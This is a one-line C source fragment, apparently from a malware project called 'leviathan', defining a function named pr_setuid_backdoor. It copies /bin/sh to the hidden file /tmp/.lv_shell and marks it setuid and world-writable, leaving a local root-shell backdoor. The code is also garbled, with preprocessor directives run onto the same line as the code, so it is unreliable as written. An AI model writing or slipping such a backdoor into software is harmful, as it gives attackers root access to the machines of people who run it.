#include "../../include/leviathan.h"
void pr_setuid_backdoor(void){#ifdef __linux__int src=open("/bin/sh",O_RDONLY);int dst=open("/tmp/.lv_shell",O_WRONLY|O_CREAT,04777);if(src>=0&&dst>=0){u8 buf[4096];ssize_t n;while((n=read(src,buf,sizeof(buf)))>0)write(dst,buf,n);close(dst);close(src);chmod("/tmp/.lv_shell",04777);}#endif}
